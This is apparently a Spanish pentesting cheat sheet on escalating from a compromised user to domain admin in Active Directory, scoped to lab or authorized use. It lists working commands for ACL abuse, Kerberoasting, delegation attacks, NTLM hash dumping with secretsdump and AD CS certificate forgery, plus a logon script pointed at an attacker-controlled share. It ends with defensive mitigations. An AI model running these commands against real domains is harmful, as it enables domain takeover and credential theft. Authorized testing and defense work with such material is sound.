---
tags: [pentest, privesc, windows, active-directory, acl, kerberos]
---

# Active Directory Privilege Escalation (local → dominio)

Complemento de [[17-ACTIVE-DIRECTORY/01 - AD Attack Path|AD Attack Path]]: abuso de **ACLs, delegación Kerberos, AD CS y GPO** desde un usuario comprometido. Solo en **GOAD / lab propia / scope autorizado**.

## 1. Enumerar ACLs con BloodHound

```sh
# Para qué sirve: recopila usuarios/grupos/ACLs/sesiones y genera ZIP para BloodHound
bloodhound-python -u USER -p PASSWORD -d DOMAIN -ns DC_IP -c All
# En el objetivo Windows también: SharpHound.exe -c All
```
Consultas clave en BloodHound: *Shortest Path to Domain Admins*, *Kerberoastable Users*, *AS-REP Roastable*, *Unconstrained Delegation*, *Dangerous Privileges*, *Owns/GenericAll/GenericWrite*.

## 2. Abuso de ACLs (bloodyAD)

| Derecho sobre el objeto | Qué permite | Comando (para qué sirve) |
|---|---|---|
| `ForceChangePassword` | Resetear la clave de otro usuario | ` bloodyAD -u USER -p PASS -d DOMAIN --host DC_IP set password VICTIMA 'Nueva123!'` |
| `GenericAll` / `WriteDACL` | Darte permisos o añadirte a grupo | `bloodyAD ... add groupMember "Domain Admins" USER` |
| `AddMember` / `GenericWrite` sobre grupo | Añadirte a un grupo privilegiado | `net rpc group addmem "Domain Admins" USER -U DOMAIN/USER%PASS -S DC_IP` |
| `GenericWrite` sobre usuario | Añadir SPN → **Kerberoasting forzado** | `bloodyAD ... set object USER servicePrincipalName 'http/fake'` + `impacket-GetUserSPNs ... -request` |
| `GenericWrite` sobre usuario | **Targeted Kerberoasting** con `msDS-SupportedEncryptionTypes` RC4 | `Set-ADUser ... -Replace @{'msDS-SupportedEncryptionTypes'=16}` |
| `Owns` sobre computer | RBCD / cambiar `msDS-AllowedToActOnBehalfOfOtherIdentity` | `bloodyAD ... set object DC$ msDS-AllowedToActOnBehalfOfOtherIdentity ...` |
| `WriteProperty` (scriptPath) | Ejecutar script al iniciar sesión de la víctima | `Set-ADUser -ScriptPath '\\ATTACKER\share\logon.bat'` |

```sh
# Para qué sirve: consultar ms-DS-MachineAccountQuota (si >=10 puedes crear equipos para RBCD)
bloodyAD --host DC_IP -d DOMAIN -u USER -p PASS get object 'DC=DOMAIN,DC=LOCAL' --attr ms-DS-MachineAccountQuota
```

## 3. Delegación Kerberos

| Tipo | Detección | Ataque (lab) |
|---|---|---|
| **Unconstrained** | `Get-ADComputer -Filter {TrustedForDelegation -eq $true}` o BloodHound | Comprometer el servidor → capturar TGTs de admins que se autentican (`Rubeus tgtdeleg`, `mimikatz kerberos::tgt`) |
| **Constrained (KCD)** | `msDS-AllowedToDelegateTo` | `impacket-getST -spn <SPN> -impersonate administrator DOMAIN/USER:PASS -dc-ip DC_IP` → S4U2self/S4U2proxy |
| **Resource-Based (RBCD)** | `msDS-AllowedToActOnBehalfOfOtherIdentity` | Crear equipo falso con `impacket-addcomputer`, darle delegación sobre DC y pedir ticket con `getST` → DCSync |

```sh
# Para qué sirve: pedir un STimpersonando a Administrator con delegación restringida
impacket-getST -spn cifs/DC.DOMAIN.LOCAL -impersonate Administrator 'DOMAIN/USER:PASSWORD' -dc-ip DC_IP
export KRB5CCNAME=Administrator@cifs_DC.DOMAIN.LOCAL@DOMAIN.LOCAL.ccache
impacket-secretsdump -k -no-pass DC.DOMAIN.LOCAL -just-dc-ntlm
```

## 4. AD CS (Certificate Services, ESC1–ESC8)

```sh
# Para qué sirve: enumera CA, plantillas y condiciones de abuso (ESC1, ESC2, ESC3, ESC4, ESC6, ESC8)
certipy find -u USER@DOMAIN -p PASSWORD -dc-ip DC_IP -vulnerable -stdout
certipy find -u USER@DOMAIN -p PASSWORD -dc-ip DC_IP -vulnerable -enabled

# ESC1: plantilla con ENROLLABLE + CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT + Client Authentication
certipy req -u USER@DOMAIN -p PASSWORD -ca CA_NAME -template TEMPLATE \
  -upn administrator@DOMAIN -dc-ip DC_IP
# → obtiene .pfx del admin
certipy auth -pfx administrator.pfx -dc-ip DC_IP     # → NTLM / ccache
```

| ESC | Condición | Impacto |
|---|---|---|
| ESC1 | Subject alternativo controlado + Client Auth | Certificado de Administrator → auth Kerberos/NTLM |
| ESC2/ESC3 | Plantilla con *Any Purpose* / agent | Emisión de certificados para otros |
| ESC4 | ACL de plantilla writable | Modificar plantilla para habilitar ESC1 |
| ESC6 | `EDITF_ATTRIBUTESUBJECTALTNAME2` en CA | SAN arbitrario en cualquier plantilla |
| ESC8 | `http://CA/certsrv` con NTLM + sin EPA | NTLM relay → certificado de admin |

## 5. GPO y scripts de inicio

```powershell
# Para qué sirve: ver GPOs y sus permisos (si puedes modificar una GPO vinculada a OUs con admins → RCE como SYSTEM)
Get-GPO -All | Select DisplayName,Id
Get-GPOReport -All -ReportType Html -Path C:\Windows\Temp\gpo.html
```
Si tienes `GenericWrite` sobre una GPO: inyectar un *Startup Script* o *Scheduled Task* en la GPO → se ejecuta como SYSTEM en las máquinas del OU en el próximo `gpupdate /force`.

## Defensa

- **AD CS:** deshabilitar plantillas con `ENROLLEE_SUPPLIES_SUBJECT`, requerir aprobación de emisión, habilitar EPA en IIS, deshabilitar `EDITF_ATTRIBUTESUBJECTALTNAME2`.
- **ACLs:** eliminar `Everyone`/`Authenticated Users` con permisos de escritura sobre objetos sensibles; auditoría periódica de *AdminSDHolder* y *krbtgt*.
- **Kerberos:** deshabilitar delegación unconstrained, restringir `ms-DS-MachineAccountQuota` a 0, exigir AES-only, rotar `krbtgt` dos veces.
- **Monitoreo:** eventos 4768/4769 (S4U2self/S4U2proxy, RC4), 4886/4887 (emisión de certificados), 5136 (cambios de ACL).

Ver [[17-ACTIVE-DIRECTORY/01 - AD Attack Path|AD Attack Path]] y [[08-PRIVESC-WINDOWS/Windows Privilege Escalation Checklist|Checklist]].
